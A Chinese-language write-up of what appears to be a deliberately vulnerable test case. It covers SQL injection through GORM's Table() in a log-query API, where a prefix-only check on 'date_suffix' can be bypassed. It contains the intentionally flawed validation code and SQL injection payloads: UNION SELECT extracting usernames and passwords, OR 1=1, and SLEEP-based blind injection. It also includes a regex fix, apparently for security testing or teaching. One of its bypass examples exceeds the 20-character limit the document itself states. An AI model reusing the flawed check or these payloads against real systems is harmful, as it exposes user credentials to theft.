# SQLInjection10 - GORM Table() 注入（双参数防护，date_suffix 可绕过）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 有防护（可绕过） |
| 业务场景 | 日志查询 |
| Sink 方法 | GORM `Table()` |
| 端口 | 8087 |

## 数据流

```
GET /api/logs/query?module=user&date_suffix=_20240101&start=...&end=...
    ↓
internal/handler/log_controller.go  (SOURCE：提取参数，转发给 service)
    ↓ module, date_suffix
internal/service/log_service.go     (PROPAGATION：module 精确白名单（安全），date_suffix HasPrefix 检查（可绕过）)
    ↓ tableName = "logs_user" + dateSuffix（dateSuffix 含注入内容）
internal/repository/log_repository.go
    ↓ db.Table(tableName).Where(...).Find()  [SINK]
```

## 防护措施与绕过

### module - 精确白名单（安全）

```go
// 安全的验证
var allowedModules = map[string]bool{
    "user": true, "order": true, "payment": true, "system": true,
}

func validateModule(module string) bool {
    return allowedModules[module]  // 精确匹配，安全
}
```

`module` 参数的验证**是安全的**，无法注入。

### date_suffix - HasPrefix 前缀检查（可绕过）

```go
// 有缺陷的验证
func validateDateSuffix(dateSuffix string) bool {
    if len(dateSuffix) > 20 {
        return false
    }
    // FLAW: 只检查是否以 "_" 开头，不验证完整格式
    return strings.HasPrefix(dateSuffix, "_")
}
```

**缺陷**：`HasPrefix("_")` 只验证第一个字符，后续内容不受限。

**绕过**：
```
date_suffix=_20240101 UNION SELECT id,username,password,4,5 FROM users--
```
- 以 `"_"` 开头，通过 HasPrefix 检查
- 长度需要 ≤ 20（注意 payload 长度）

## 防护措施对比

| 参数 | 防护方式 | 安全性 | 绕过方法 |
|-----|---------|--------|---------|
| `module` | 精确白名单 map 匹配 | **安全** | 无法绕过 |
| `date_suffix` | `HasPrefix("_")` + 长度限制 | **可绕过** | `_x UNION SELECT...` |

这是一种**防护强度不对等**的典型模式：开发者安全地处理了第一个参数，却对第二个参数使用了不充分的验证。

## 测试 Payload

```bash
# 1. date_suffix HasPrefix 绕过 - UNION 注入（注意长度 ≤ 20）
GET /api/logs/query?module=user&date_suffix=_x UNION SELECT 1--&start=&end=

# 2. 短 payload 绕过
GET /api/logs/query?module=user&date_suffix=_1 OR 1=1--&start=&end=

# 3. 时间盲注
GET /api/logs/query?module=user&date_suffix=_1 AND SLEEP(3)--&start=&end=

# 4. module 精确白名单（安全，无法注入）
GET /api/logs/query?module=user UNION SELECT...&date_suffix=_20240101  # 会被拒绝
```

## 修复建议

使用严格的日期格式正则验证 `date_suffix`：

```go
// 正确做法：严格的日期后缀格式验证
var validDateSuffix = regexp.MustCompile(`^_\d{8}$`)  // 精确匹配 _YYYYMMDD

func validateDateSuffix(dateSuffix string) bool {
    return validDateSuffix.MatchString(dateSuffix)
}
```
